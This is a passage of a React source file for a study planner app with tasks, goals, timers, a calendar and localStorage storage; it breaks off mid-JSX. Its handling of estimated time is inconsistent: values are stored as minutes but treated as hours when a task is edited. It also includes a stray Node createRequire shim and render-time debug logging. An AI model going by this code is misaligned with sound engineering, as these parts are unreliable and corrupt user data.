import React, { useState, useEffect } from 'react';
import './App.css';
import { createRequire } from 'module';

var require = createRequire(import.meta.url);
var module = { exports: {} };

// Hook for managing local storage
const useLocalStorage = (key, initialValue) => {
  const [storedValue, setStoredValue] = useState(() => {
    try {
      const item = window.localStorage.getItem(key);
      return item ? JSON.parse(item) : initialValue;
    } catch (error) {
      return initialValue;
    }
  });

  const setValue = (value) => {
    try {
      const valueToStore =
        value instanceof Function ? value(storedValue) : value;
      setStoredValue(valueToStore);
      window.localStorage.setItem(key, JSON.stringify(valueToStore));
    } catch (error) {
      console.error(error);
    }
  };

  return [storedValue, setValue];
};

// Time conversion constants (explicit, correct)
const TIME_CONSTANTS = {
  MS_PER_SECOND: 1000,
  SECONDS_PER_MINUTE: 60,
  MINUTES_PER_HOUR: 60,
  MS_PER_MINUTE: 60 * 1000, // 60,000 ms
  MS_PER_HOUR: 60 * 60 * 1000, // 3,600,000 ms
  SECONDS_PER_HOUR: 60 * 60, // 3,600 seconds
};

// Helper function to convert minutes to milliseconds (for precise progress calculation)
const minutesToMilliseconds = (minutes) => {
  return minutes * TIME_CONSTANTS.MS_PER_MINUTE; // minutes * 60 * 1000
};

// Helper function to convert milliseconds to seconds with explicit calculation
const msToSeconds = (milliseconds) => {
  return milliseconds / TIME_CONSTANTS.MS_PER_SECOND;
};

// Helper function to convert minutes to seconds (for progress calculation)
const minutesToSeconds = (minutes) => {
  return minutes * TIME_CONSTANTS.SECONDS_PER_MINUTE;
};

// Helper function to convert milliseconds to hours with explicit calculation
const msToHours = (milliseconds) => {
  return milliseconds / TIME_CONSTANTS.MS_PER_HOUR;
};

// Helper function to convert minutes to hours
const minutesToHours = (minutes) => {
  return minutes / TIME_CONSTANTS.MINUTES_PER_HOUR;
};

// Helper function to convert hours to minutes
const hoursToMinutes = (hours) => {
  return hours * TIME_CONSTANTS.MINUTES_PER_HOUR;
};
const normalizeTaskDates = (tasks) => {
  try {
    if (!Array.isArray(tasks)) return [];
    return tasks.map((task) => ({
      ...task,
      createdAt: task.createdAt ? new Date(task.createdAt) : null,
      dueDate: task.dueDate ? new Date(task.dueDate) : null,
      completedAt: task.completedAt ? new Date(task.completedAt) : null,
    }));
  } catch (error) {
    console.error('Error normalizing task dates:', error);
    return [];
  }
};

const normalizeGoalDates = (goals) => {
  try {
    if (!Array.isArray(goals)) return [];
    return goals.map((goal) => ({
      ...goal,
      createdAt: goal.createdAt ? new Date(goal.createdAt) : null,
      targetDate: goal.targetDate ? new Date(goal.targetDate) : null,
    }));
  } catch (error) {
    console.error('Error normalizing goal dates:', error);
    return [];
  }
};

// Helper function to format time in appropriate units
const formatTime = (hours) => {
  const minutes = Math.round(hours * 60);
  if (minutes < 60) {
    return `${minutes}m`;
  } else {
    const hrs = Math.floor(minutes / 60);
    const mins = minutes % 60;
    return mins > 0 ? `${hrs}h ${mins}m` : `${hrs}h`;
  }
};

function App() {
  const [activeTab, setActiveTab] = useState('dashboard');
  const [theme, setTheme] = useLocalStorage('studyPlannerTheme', 'light');

  // Simple state management - direct useState instead of complex useLocalStorage
  const [tasks, setTasks] = useState(() => {
    try {
      const saved = localStorage.getItem('studyPlannerTasks');
      if (saved) {
        const parsed = JSON.parse(saved);
        // Migrate old data: if estimatedTime < 24, it's likely in hours, so convert to minutes
        const migrated = parsed.map((task) => ({
          ...task,
          estimatedTime:
            task.estimatedTime < 24
              ? task.estimatedTime * 60
              : task.estimatedTime,
        }));
        return normalizeTaskDates(migrated);
      }
      return [];
    } catch (error) {
      console.error('Error loading tasks:', error);
      return [];
    }
  });

  const [goals, setGoals] = useState(() => {
    try {
      const saved = localStorage.getItem('studyPlannerGoals');
      if (saved) {
        const parsed = JSON.parse(saved);
        // Migrate old data: if estimatedTime < 24, it's likely in hours, so convert to minutes
        const migrated = parsed.map((goal) => ({
          ...goal,
          estimatedTime:
            goal.estimatedTime < 24
              ? goal.estimatedTime * 60
              : goal.estimatedTime,
        }));
        return normalizeGoalDates(migrated);
      }
      return [];
    } catch (error) {
      console.error('Error loading goals:', error);
      return [];
    }
  }); // Save to localStorage whenever tasks/goals change
  useEffect(() => {
    try {
      localStorage.setItem('studyPlannerTasks', JSON.stringify(tasks));
    } catch (error) {
      console.error('Error saving tasks:', error);
    }
  }, [tasks]);

  useEffect(() => {
    try {
      localStorage.setItem('studyPlannerGoals', JSON.stringify(goals));
    } catch (error) {
      console.error('Error saving goals:', error);
    }
  }, [goals]);
  const [currentDate, setCurrentDate] = useState(new Date());
  const [currentCalendarDate, setCurrentCalendarDate] = useState(new Date());
  const [taskFilter, setTaskFilter] = useState('all');
  const [priorityFilter, setPriorityFilter] = useState('all');
  const [showAddTaskModal, setShowAddTaskModal] = useState(false);
  const [showAddGoalModal, setShowAddGoalModal] = useState(false);
  const [showEditTaskModal, setShowEditTaskModal] = useState(false);
  const [editingTask, setEditingTask] = useState(null);

  // Timer state management
  const [activeTimers, setActiveTimers] = useState({}); // { taskId: { startTime, elapsedTime, isRunning } }
  const [activeGoalTimers, setActiveGoalTimers] = useState({}); // { goalId: { startTime, elapsedTime, isRunning } }

  // Toast notification state
  const [toasts, setToasts] = useState([]);

  // Toast functions
  const addToast = (message, type = 'success', duration = 3000) => {
    const id = Date.now() + Math.random();
    const toast = { id, message, type, duration };
    setToasts((prev) => [...prev, toast]);

    // Auto remove toast after duration
    setTimeout(() => {
      removeToast(id);
    }, duration);
  };

  const removeToast = (id) => {
    setToasts((prev) => prev.filter((toast) => toast.id !== id));
  };

  const [taskForm, setTaskForm] = useState({
    title: '',
    description: '',
    priority: 'medium',
    category: 'assignment',
    dueDate: '',
    estimatedTime: '',
  });
  const [goalForm, setGoalForm] = useState({
    title: '',
    description: '',
    targetDate: '',
    category: 'academic',
    estimatedTime: '',
  });

  // Apply theme on load and change
  useEffect(() => {
    document.documentElement.setAttribute('data-theme', theme);
  }, [theme]);

  // Update current date
  useEffect(() => {
    const timer = setInterval(() => {
      setCurrentDate(new Date());
    }, 60000);
    return () => clearInterval(timer);
  }, []);

  // Timer functionality useEffect
  // Timer functionality useEffect
  useEffect(() => {
    const interval = setInterval(() => {
      // Update task timers
      setActiveTimers((prevTimers) => {
        const updatedTimers = { ...prevTimers };
        let hasActiveTimers = false;

        Object.keys(updatedTimers).forEach((taskId) => {
          if (updatedTimers[taskId].isRunning) {
            hasActiveTimers = true;
            const startTime = updatedTimers[taskId].startTime;
            // Use baseElapsedTime instead of previously accumulated elapsedTime to prevent double counting
            const baseElapsedMs = updatedTimers[taskId].baseElapsedTime || 0;
            const sessionElapsedMs = Date.now() - startTime;
            const totalElapsedMs = baseElapsedMs + sessionElapsedMs;

            setTasks((prevTasks) =>
              prevTasks.map((task) => {
                if (task.id === taskId) {
                  const taskEstimatedMinutes =
                    task.estimatedTime > 0 ? task.estimatedTime : 30;
                  const totalTimeMs = taskEstimatedMinutes * 60 * 1000;
                  const rawProgressPercentage =
                    (totalElapsedMs / totalTimeMs) * 100;
                  const progressPercentage = Math.min(
                    Math.max(rawProgressPercentage, 0),
                    100,
                  );

                  if (
                    progressPercentage >= 100 &&
                    updatedTimers[taskId].isRunning
                  ) {
                    updatedTimers[taskId] = {
                      ...updatedTimers[taskId],
                      isRunning: false,
                      elapsedTime: totalElapsedMs,
                    };
                    addToast(`Task "${task.title}" completed!`, 'success');
                  } else {
                    updatedTimers[taskId] = {
                      ...updatedTimers[taskId],
                      elapsedTime: totalElapsedMs,
                    };
                  }

                  return {
                    ...task,
                    progress: Math.round(progressPercentage),
                    timeSpent: totalElapsedMs,
                    status:
                      progressPercentage >= 100
                        ? 'completed'
                        : progressPercentage > 0
                          ? 'in-progress'
                          : 'pending',
                  };
                }
                return task;
              }),
            );
          }
        });

        return hasActiveTimers ? updatedTimers : prevTimers;
      });

      // Update goal timers
      setActiveGoalTimers((prevTimers) => {
        const updatedTimers = { ...prevTimers };
        let hasActiveTimers = false;

        Object.keys(updatedTimers).forEach((goalId) => {
          if (updatedTimers[goalId].isRunning) {
            hasActiveTimers = true;
            const startTime = updatedTimers[goalId].startTime;
            // Use baseElapsedTime to prevent double counting
            const baseElapsedMs = updatedTimers[goalId].baseElapsedTime || 0;
            const sessionElapsedMs = Date.now() - startTime;
            const totalElapsedMs = baseElapsedMs + sessionElapsedMs;

            setGoals((prevGoals) =>
              prevGoals.map((goal) => {
                if (goal.id === goalId) {
                  const goalEstimatedMinutes =
                    goal.estimatedTime > 0 ? goal.estimatedTime : 60;
                  const totalTimeMs = goalEstimatedMinutes * 60 * 1000;
                  const rawProgressPercentage =
                    (totalElapsedMs / totalTimeMs) * 100;
                  const progressPercentage = Math.min(
                    Math.max(rawProgressPercentage, 0),
                    100,
                  );

                  if (
                    progressPercentage >= 100 &&
                    updatedTimers[goalId].isRunning
                  ) {
                    updatedTimers[goalId] = {
                      ...updatedTimers[goalId],
                      isRunning: false,
                      elapsedTime: totalElapsedMs,
                    };
                    addToast(`Goal "${goal.title}" completed!`, 'success');
                  } else {
                    updatedTimers[goalId] = {
                      ...updatedTimers[goalId],
                      elapsedTime: totalElapsedMs,
                    };
                  }

                  return {
                    ...goal,
                    progress: Math.round(progressPercentage),
                    timeSpent: totalElapsedMs,
                    status:
                      progressPercentage >= 100
                        ? 'completed'
                        : progressPercentage > 0
                          ? 'in-progress'
                          : 'active',
                  };
                }
                return goal;
              }),
            );
          }
        });

        return hasActiveTimers ? updatedTimers : prevTimers;
      });
    }, 1000);

    return () => clearInterval(interval);
  }, [setTasks, setGoals]);

  // Timer functions
  // Task Timer functions
  // Timer functions
  const startTimer = (taskId) => {
    setActiveTimers((prev) => {
      const existingTimer = prev[taskId];
      const previousElapsed = existingTimer?.elapsedTime || 0;

      return {
        ...prev,
        [taskId]: {
          startTime: Date.now(),
          baseElapsedTime: previousElapsed, // Store previous time separately
          elapsedTime: previousElapsed,
          isRunning: true,
        },
      };
    });
    addToast('Timer started!', 'success');
  };

  const pauseTimer = (taskId) => {
    setActiveTimers((prev) => {
      const timer = prev[taskId];
      if (!timer || !timer.isRunning) return prev;

      // Correctly calculate total milliseconds
      const sessionElapsedMs = Date.now() - timer.startTime;
      const totalElapsedMs = (timer.baseElapsedTime || 0) + sessionElapsedMs;

      return {
        ...prev,
        [taskId]: {
          ...timer,
          elapsedTime: totalElapsedMs,
          isRunning: false,
        },
      };
    });
    addToast('Timer paused', 'info');
  };

  const stopTimer = (taskId) => {
    setActiveTimers((prev) => {
      const newTimers = { ...prev };
      delete newTimers[taskId];
      return newTimers;
    });
    addToast('Timer stopped', 'info');
  };

  // Goal timer functions
  const startGoalTimer = (goalId) => {
    setActiveGoalTimers((prev) => {
      const existingTimer = prev[goalId];
      const previousElapsed = existingTimer?.elapsedTime || 0;

      return {
        ...prev,
        [goalId]: {
          startTime: Date.now(),
          baseElapsedTime: previousElapsed, // Store previous time separately
          elapsedTime: previousElapsed,
          isRunning: true,
        },
      };
    });
    addToast('Goal timer started!', 'success');
  };

  const pauseGoalTimer = (goalId) => {
    setActiveGoalTimers((prev) => {
      const timer = prev[goalId];
      if (!timer || !timer.isRunning) return prev;

      // Correctly calculate total milliseconds
      const sessionElapsedMs = Date.now() - timer.startTime;
      const totalElapsedMs = (timer.baseElapsedTime || 0) + sessionElapsedMs;

      return {
        ...prev,
        [goalId]: {
          ...timer,
          elapsedTime: totalElapsedMs,
          isRunning: false,
        },
      };
    });
    addToast('Goal timer paused', 'info');
  };

  const stopGoalTimer = (goalId) => {
    setActiveGoalTimers((prev) => {
      const newTimers = { ...prev };
      delete newTimers[goalId];
      return newTimers;
    });
    addToast('Goal timer stopped', 'info');
  };

  // Format elapsed time from milliseconds to human readable format
  const formatElapsedTimeFromMs = (milliseconds) => {
    if (!milliseconds) return '0s';
    const totalSeconds = Math.round(milliseconds / 1000);
    const hours = Math.floor(totalSeconds / 3600);
    const minutes = Math.floor((totalSeconds % 3600) / 60);
    const remainingSeconds = totalSeconds % 60;

    if (hours > 0) {
      return `${hours}h ${minutes}m ${remainingSeconds}s`;
    } else if (minutes > 0) {
      return `${minutes}m ${remainingSeconds}s`;
    }
    return `${remainingSeconds}s`;
  };

  // Format elapsed time from seconds to human readable format
  const formatElapsedTimeFromSeconds = (seconds) => {
    if (!seconds) return '0s';
    const totalSeconds = Math.round(seconds);
    const hours = Math.floor(totalSeconds / 3600);
    const minutes = Math.floor((totalSeconds % 3600) / 60);
    const remainingSeconds = totalSeconds % 60;

    if (hours > 0) {
      return `${hours}h ${minutes}m ${remainingSeconds}s`;
    } else if (minutes > 0) {
      return `${minutes}m ${remainingSeconds}s`;
    }
    return `${remainingSeconds}s`;
  };

  // Format estimated time from minutes to human readable format
  const formatEstimatedTime = (minutes) => {
    if (!minutes) return '0m';
    const totalMinutes = Math.round(minutes);
    const hrs = Math.floor(totalMinutes / 60);
    const mins = totalMinutes % 60;

    if (hrs > 0) {
      return `${hrs}h ${mins}m`;
    }
    return `${mins}m`;
  };

  const formatElapsedTime = (hours) => {
    if (!hours) return '0m';
    const totalMinutes = Math.round(hours * 60);
    const hrs = Math.floor(totalMinutes / 60);
    const mins = totalMinutes % 60;

    if (hrs > 0) {
      return `${hrs}h ${mins}m`;
    }
    return `${mins}m`;
  };

  // Global functions (same as original)
  const switchTab = (tabName) => {
    setActiveTab(tabName);
  };

  const toggleTheme = () => {
    const newTheme = theme === 'light' ? 'dark' : 'light';
    setTheme(newTheme);
    addToast(`Switched to ${newTheme} mode`, 'info', 2000);
  };

  const openAddTaskModal = () => {
    setShowAddTaskModal(true);
  };

  const openAddGoalModal = () => {
    setShowAddGoalModal(true);
  };

  const closeModal = (modalId) => {
    if (modalId === 'add-task-modal') {
      setShowAddTaskModal(false);
      setTaskForm({
        title: '',
        description: '',
        priority: 'medium',
        category: 'assignment',
        dueDate: '',
        estimatedTime: '',
      });
    } else if (modalId === 'edit-task-modal') {
      setShowEditTaskModal(false);
      setEditingTask(null);
      setTaskForm({
        title: '',
        description: '',
        priority: 'medium',
        category: 'assignment',
        dueDate: '',
        estimatedTime: '',
      });
    } else if (modalId === 'add-goal-modal') {
      setShowAddGoalModal(false);
      setGoalForm({
        title: '',
        description: '',
        targetDate: '',
        category: 'academic',
        estimatedTime: '',
      });
    }
  };

  const previousMonth = () => {
    const newDate = new Date(currentCalendarDate);
    newDate.setMonth(newDate.getMonth() - 1);
    setCurrentCalendarDate(newDate);
  };

  const nextMonth = () => {
    const newDate = new Date(currentCalendarDate);
    newDate.setMonth(newDate.getMonth() + 1);
    setCurrentCalendarDate(newDate);
  };

  const changeMonth = (monthValue) => {
    const newDate = new Date(currentCalendarDate);
    newDate.setMonth(parseInt(monthValue));
    setCurrentCalendarDate(newDate);
  };

  const changeYear = (yearValue) => {
    const newDate = new Date(currentCalendarDate);
    newDate.setFullYear(parseInt(yearValue));
    setCurrentCalendarDate(newDate);
  };

  const goToToday = () => {
    setCurrentCalendarDate(new Date());
  };

  // Calendar rendering functions
  const isSameDay = (date1, date2) => {
    if (!date1 || !date2) return false;

    // Convert to Date objects if they're strings
    const d1 = date1 instanceof Date ? date1 : new Date(date1);
    const d2 = date2 instanceof Date ? date2 : new Date(date2);

    // Check if dates are valid
    if (isNaN(d1.getTime()) || isNaN(d2.getTime())) return false;

    return d1.toDateString() === d2.toDateString();
  };

  const getTasksForDate = (date) => {
    return tasks.filter(
      (task) => task.dueDate && isSameDay(task.dueDate, date),
    );
  };

  const selectDate = (dateString) => {
    const selectedDate = new Date(dateString);
    setCurrentCalendarDate(
      new Date(selectedDate.getFullYear(), selectedDate.getMonth(), 1),
    );
  };

  const renderCalendar = () => {
    const year = currentCalendarDate.getFullYear();
    const month = currentCalendarDate.getMonth();

    const firstDay = new Date(year, month, 1);
    const startDate = new Date(firstDay);
    startDate.setDate(startDate.getDate() - firstDay.getDay());

    const calendar = [];
    const currentDate = new Date(startDate);

    // Generate 6 weeks (42 days)
    for (let week = 0; week < 6; week++) {
      for (let day = 0; day < 7; day++) {
        const dayData = {
          date: new Date(currentDate),
          isCurrentMonth: currentDate.getMonth() === month,
          isToday: isSameDay(currentDate, new Date()),
          tasks: getTasksForDate(currentDate),
        };
        calendar.push(dayData);
        currentDate.setDate(currentDate.getDate() + 1);
      }
    }

    return calendar;
  };

  // Task management functions
  const toggleTaskStatus = (taskId) => {
    const task = tasks.find((t) => t.id === taskId);
    if (task) {
      const newStatus = task.status === 'completed' ? 'pending' : 'completed';
      const actionText =
        newStatus === 'completed' ? 'completed' : 'marked as pending';

      setTasks((prevTasks) =>
        prevTasks.map((t) =>
          t.id === taskId
            ? {
                ...t,
                status: newStatus,
                progress: newStatus === 'completed' ? 100 : 0,
                completedAt: newStatus === 'completed' ? new Date() : null,
              }
            : t,
        ),
      );

      addToast(`Task "${task.title}" ${actionText}!`, 'success');
    }
  };

  const deleteTask = (taskId) => {
    const task = tasks.find((t) => t.id === taskId);
    if (task && window.confirm('Are you sure you want to delete this task?')) {
      setTasks((prevTasks) => prevTasks.filter((t) => t.id !== taskId));
      addToast(`Task "${task.title}" deleted successfully`, 'info');
    }
  };

  const editTask = (taskId) => {
    const task = tasks.find((t) => t.id === taskId);
    if (task) {
      setEditingTask(task);
      setTaskForm({
        title: task.title,
        description: task.description,
        priority: task.priority,
        category: task.category,
        dueDate: task.dueDate ? task.dueDate.toISOString().split('T')[0] : '',
        estimatedTime: task.estimatedTime
          ? Math.round(hoursToMinutes(task.estimatedTime)).toString()
          : '', // Convert hours back to minutes
      });
      setShowEditTaskModal(true);
    }
  };

  const updateTaskProgress = (taskId, progress) => {
    const progressValue = Math.max(0, Math.min(100, parseInt(progress)));
    setTasks((prevTasks) =>
      prevTasks.map((task) =>
        task.id === taskId
          ? {
              ...task,
              progress: progressValue,
              status:
                progressValue === 100
                  ? 'completed'
                  : progressValue > 0
                    ? 'in-progress'
                    : 'pending',
              completedAt: progressValue === 100 ? new Date() : null,
            }
          : task,
      ),
    );
  };

  // Goal management functions
  const editGoal = (goalId) => {
    // Implementation for editing goals
  };

  const deleteGoal = (goalId) => {
    if (window.confirm('Are you sure you want to delete this goal?')) {
      setGoals((prevGoals) => prevGoals.filter((goal) => goal.id !== goalId));
    }
  };

  const updateGoalProgress = (goalId, progress) => {
    const progressValue = Math.max(0, Math.min(100, parseInt(progress)));
    setGoals((prevGoals) =>
      prevGoals.map((goal) =>
        goal.id === goalId
          ? {
              ...goal,
              progress: progressValue,
              status: progressValue === 100 ? 'completed' : 'active',
            }
          : goal,
      ),
    );
  };

  // Form submission functions
  const handleAddTask = (e) => {
    e.preventDefault();

    if (!taskForm.title.trim()) {
      addToast('Please enter a task title', 'error');
      return;
    }

    const newTask = {
      id: Date.now().toString(),
      title: taskForm.title.trim(),
      description: taskForm.description.trim(),
      priority: taskForm.priority,
      category: taskForm.category,
      dueDate: taskForm.dueDate ? new Date(taskForm.dueDate) : null,
      estimatedTime: parseFloat(taskForm.estimatedTime) || 0, // Store 0 if no time provided
      userProvidedTime: Boolean(
        taskForm.estimatedTime && parseFloat(taskForm.estimatedTime) > 0,
      ), // Track if user provided time
      status: 'pending',
      progress: 0,
      createdAt: new Date(),
      completedAt: null,
      timeSpent: 0,
    };

    // Update state - this will trigger localStorage save via useEffect
    setTasks((prevTasks) => [...prevTasks, newTask]);

    // Task added successfully - timer must be started manually
    addToast(`Task "${newTask.title}" added successfully!`, 'success');

    closeModal('add-task-modal');
  };

  const handleEditTask = (e) => {
    e.preventDefault();
    if (!taskForm.title.trim()) {
      addToast('Please enter a task title', 'error');
      return;
    }

    if (!editingTask) {
      addToast('No task selected for editing', 'error');
      return;
    }

    const updatedTask = {
      ...editingTask,
      title: taskForm.title.trim(),
      description: taskForm.description.trim(),
      priority: taskForm.priority,
      category: taskForm.category,
      dueDate: taskForm.dueDate ? new Date(taskForm.dueDate) : null,
      estimatedTime: minutesToHours(parseFloat(taskForm.estimatedTime) || 0), // Convert minutes to hours
    };

    setTasks((prevTasks) =>
      prevTasks.map((task) =>
        task.id === editingTask.id ? updatedTask : task,
      ),
    );
    addToast(`Task "${updatedTask.title}" updated successfully!`, 'success');
    closeModal('edit-task-modal');
  };

  const handleAddGoal = (e) => {
    e.preventDefault();

    if (!goalForm.title.trim()) {
      addToast('Please enter a goal title', 'error');
      return;
    }

    const newGoal = {
      id: Date.now().toString(),
      title: goalForm.title.trim(),
      description: goalForm.description.trim(),
      category: goalForm.category,
      targetDate: goalForm.targetDate ? new Date(goalForm.targetDate) : null,
      estimatedTime: parseFloat(goalForm.estimatedTime) || 0, // Store 0 if no time provided
      userProvidedTime: Boolean(
        goalForm.estimatedTime && parseFloat(goalForm.estimatedTime) > 0,
      ), // Track if user provided time
      status: 'active',
      progress: 0,
      timeSpent: 0,
      createdAt: new Date(),
    };

    // Update state - this will trigger localStorage save via useEffect
    setGoals((prevGoals) => [...prevGoals, newGoal]);

    // Goal added successfully - timer must be started manually
    addToast(`Goal "${newGoal.title}" added successfully!`, 'success');

    closeModal('add-goal-modal');
  };

  const handleTaskFormChange = (field, value) => {
    setTaskForm((prev) => ({
      ...prev,
      [field]: value,
    }));
  };

  const handleGoalFormChange = (field, value) => {
    setGoalForm((prev) => ({
      ...prev,
      [field]: value,
    }));
  };

  // Statistics functions
  const calculateWeeklyStats = () => {
    const today = new Date();
    const weekStart = new Date(today);
    weekStart.setDate(today.getDate() - today.getDay());

    const weeklyCompleted = tasks.filter((task) => {
      if (!task.completedAt) return false;
      const completedDate =
        task.completedAt instanceof Date
          ? task.completedAt
          : new Date(task.completedAt);
      return !isNaN(completedDate.getTime()) && completedDate >= weekStart;
    }).length;

    const totalDays = Math.max(
      1,
      Math.ceil((today - weekStart) / (1000 * 60 * 60 * 24)),
    );
    const dailyAverage = (weeklyCompleted / totalDays).toFixed(1);

    // Calculate streak
    let streak = 0;
    let currentDate = new Date(today);
    while (true) {
      const dayTasks = tasks.filter((task) => {
        if (!task.completedAt) return false;
        const completedDate =
          task.completedAt instanceof Date
            ? task.completedAt
            : new Date(task.completedAt);
        return (
          !isNaN(completedDate.getTime()) &&
          isSameDay(completedDate, currentDate)
        );
      });
      if (dayTasks.length > 0) {
        streak++;
        currentDate.setDate(currentDate.getDate() - 1);
      } else {
        break;
      }
      if (streak > 365) break; // Prevent infinite loop
    }

    return { weeklyCompleted, dailyAverage, streak };
  };

  return (
    <div className="app-container">
      {/* Header - EXACT copy of original */}
      <header className="header">
        <div className="header-content">
          <div className="header-brand">
            <div className="app-logo">
              <img src="icon.svg" alt="Smart Study Planner Logo" />
            </div>
            <h1>Smart Study Planner</h1>
          </div>
          <div className="header-actions">
            <button
              className="theme-toggle"
              onClick={toggleTheme}
              title="Toggle Dark/Light Mode"
            >
              <i
                className={`fas fa-${theme === 'light' ? 'moon' : 'sun'}`}
                id="theme-icon"
              ></i>
            </button>
            <span className="current-date" id="current-date">
              {currentDate.toLocaleDateString('en-US', {
                weekday: 'long',
                year: 'numeric',
                month: 'long',
                day: 'numeric',
              })}
            </span>
            <button className="btn-primary" onClick={openAddTaskModal}>
              <i className="fas fa-plus"></i> Add Task
            </button>
          </div>
        </div>
      </header>

      {/* Navigation - EXACT copy of original */}
      <nav className="nav-tabs">
        <button
          className={`nav-tab ${activeTab === 'dashboard' ? 'active' : ''}`}
          onClick={() => switchTab('dashboard')}
        >
          <i className="fas fa-tachometer-alt"></i> Dashboard
        </button>
        <button
          className={`nav-tab ${activeTab === 'tasks' ? 'active' : ''}`}
          onClick={() => switchTab('tasks')}
        >
          <i className="fas fa-tasks"></i> Tasks
        </button>
        <button
          className={`nav-tab ${activeTab === 'calendar' ? 'active' : ''}`}
          onClick={() => switchTab('calendar')}
        >
          <i className="fas fa-calendar-alt"></i> Calendar
        </button>
        <button
          className={`nav-tab ${activeTab === 'goals' ? 'active' : ''}`}
          onClick={() => switchTab('goals')}
        >
          <i className="fas fa-bullseye"></i> Goals
        </button>
        <button
          className={`nav-tab ${activeTab === 'statistics' ? 'active' : ''}`}
          onClick={() => switchTab('statistics')}
        >
          <i className="fas fa-chart-bar"></i> Statistics
        </button>
      </nav>

      {/* Main Content - EXACT copy of original */}
      <main className="main-content">
        {/* Dashboard Tab - EXACT copy */}
        <div
          className={`tab-content ${activeTab === 'dashboard' ? 'active' : ''}`}
          id="dashboard"
        >
          <div className="dashboard-grid">
            <div className="stats-card">
              <div className="stat-icon">
                <i className="fas fa-tasks"></i>
              </div>
              <div className="stat-info">
                <span className="stat-number" id="total-tasks">
                  {tasks.length}
                </span>
                <span className="stat-label">Total Tasks</span>
              </div>
            </div>
            <div className="stats-card">
              <div className="stat-icon">
                <i className="fas fa-check-circle"></i>
              </div>
              <div className="stat-info">
                <span className="stat-number" id="completed-tasks">
                  {tasks.filter((t) => t.status === 'completed').length}
                </span>
                <span className="stat-label">Completed</span>
              </div>
            </div>
            <div className="stats-card">
              <div className="stat-icon">
                <i className="fas fa-clock"></i>
              </div>
              <div className="stat-info">
                <span className="stat-number" id="pending-tasks">
                  {tasks.filter((t) => t.status !== 'completed').length}
                </span>
                <span className="stat-label">Pending</span>
              </div>
            </div>
            <div className="stats-card">
              <div className="stat-icon">
                <i className="fas fa-bullseye"></i>
              </div>
              <div className="stat-info">
                <span className="stat-number" id="active-goals">
                  {goals.filter((g) => g.status === 'active').length}
                </span>
                <span className="stat-label">Active Goals</span>
              </div>
            </div>
          </div>

          <div className="dashboard-sections">
            <section className="recent-tasks">
              <h2>
                <i className="fas fa-history"></i> Recent Tasks
              </h2>
              <div className="task-list" id="recent-tasks-list">
                {tasks.length === 0 ? (
                  <p className="empty-state">
                    No tasks yet. Create your first task!
                  </p>
                ) : (
                  tasks.slice(0, 5).map((task) => (
                    <div
                      key={task.id}
                      className={`task-item ${task.status} ${task.priority}-priority`}
                    >
                      <div className="task-header">
                        <span className="task-title">
                          {task.title && task.title.trim()
                            ? task.title
                            : 'Untitled Task'}
                        </span>
                        <div className="task-actions">
                          <button
                            className="task-action-btn"
                            onClick={() => toggleTaskStatus(task.id)}
                            title={
                              task.status === 'completed'
                                ? 'Mark as pending'
                                : 'Mark as completed'
                            }
                          >
                            <i
                              className={`fas fa-${
                                task.status === 'completed' ? 'undo' : 'check'
                              }`}
                            ></i>
                          </button>
                        </div>
                      </div>
                      {task.description && (
                        <div className="task-description">
                          {task.description}
                        </div>
                      )}
                      <div className="task-meta">
                        <div className="task-tags">
                          <span className="task-tag">{task.category}</span>
                          <span className="task-tag">{task.priority}</span>
                          {task.userProvidedTime && task.estimatedTime > 0 && (
                            <span className="task-tag estimated-time">
                              {formatEstimatedTime(task.estimatedTime)}
                            </span>
                          )}
                          {activeTimers[task.id] && (
                            <span className="task-tag timer-display">
                              ⏱️{' '}
                              {formatElapsedTimeFromMs(
                                activeTimers[task.id].elapsedTime,
                              )}
                            </span>
                          )}
                        </div>
                      </div>

                      {/* Timer Controls */}
                      <div className="timer-controls">
                        {!activeTimers[task.id]?.isRunning ? (
                          <button
                            className="timer-btn start-timer"
                            onClick={() => startTimer(task.id)}
                            title="Start Timer"
                          >
                            <i className="fas fa-play"></i> Start Timer
                          </button>
                        ) : (
                          <>
                            <button
                              className="timer-btn pause-timer"
                              onClick={() => pauseTimer(task.id)}
                              title="Pause Timer"
                            >
                              <i className="fas fa-pause"></i> Pause
                            </button>
                            <button
                              className="timer-btn stop-timer"
                              onClick={() => stopTimer(task.id)}
                              title="Stop Timer"
                            >
                              <i className="fas fa-stop"></i> Stop
                            </button>
                          </>
                        )}
                        {task.timeSpent > 0 && (
                          <span className="time-spent">
                            Total: {formatElapsedTimeFromMs(task.timeSpent)}
                          </span>
                        )}

                        {/* Progress bar for tasks */}
                        <div
                          className="timer-progress"
                          style={{ marginTop: '8px' }}
                        >
                          {(() => {
                            const currentTimeMs =
                              activeTimers[task.id]?.elapsedTime ||
                              task.timeSpent ||
                              0;
                            const totalTimeMs =
                              (task.estimatedTime > 0
                                ? task.estimatedTime
                                : 30) *
                              60 *
                              1000; // Use default 30 min if no time provided
                            const rawProgressPercentage =
                              (currentTimeMs / totalTimeMs) * 100;
                            const progressPercentage = Math.min(
                              Math.max(rawProgressPercentage, 0),
                              100,
                            ); // Clamp [0,100]
                            const isOvertime = rawProgressPercentage > 100;

                            // Calculate remaining time
                            const remainingMs = Math.max(
                              0,
                              totalTimeMs - currentTimeMs,
                            );
                            const remainingMin = Math.floor(
                              remainingMs / 60000,
                            );
                            const remainingSec = Math.floor(
                              (remainingMs % 60000) / 1000,
                            );

                            // Debug render progress
                            console.log(
                              `🖥️ UI RENDER DEBUG for Task "${task.title}":`,
                              {
                                currentTimeMs,
                                taskEstimatedMinutes: task.estimatedTime,
                                totalTimeMs,
                                rawProgressPercentage,
                                progressPercentage,
                                remainingMs,
                                remainingTime: `${remainingMin}m ${remainingSec}s`,
                                isOvertime,
                                formula: `${currentTimeMs}ms / ${totalTimeMs}ms * 100 = ${rawProgressPercentage.toFixed(
                                  2,
                                )}%`,
                              },
                            );

                            return (
                              <div style={{ position: 'relative' }}>
                                <div
                                  className={`timer-progress-bar ${
                                    isOvertime ? 'overtime' : ''
                                  }`}
                                  style={{
                                    width: `${progressPercentage}%`,
                                    background: isOvertime
                                      ? 'linear-gradient(90deg, #ff5722, #d32f2f)'
                                      : 'linear-gradient(90deg, var(--success-color), var(--warning-color), var(--error-color))',
                                  }}
                                ></div>
                                {isOvertime && (
                                  <div
                                    style={{
                                      position: 'absolute',
                                      right: '-5px',
                                      top: '50%',
                                      transform: 'translateY(-50%)',
                                      background: '#ff5722',
                                      color: 'white',
                                      padding: '2px 6px',
                                      borderRadius: '3px',
                                      fontSize: '10px',
                                      fontWeight: 'bold',
                                    }}
                                  >
                                    {Math.round(progressPercentage)}%
                                  </div>
                                )}
                              </div>
                            );
                          })()}
                        </div>
                      </div>
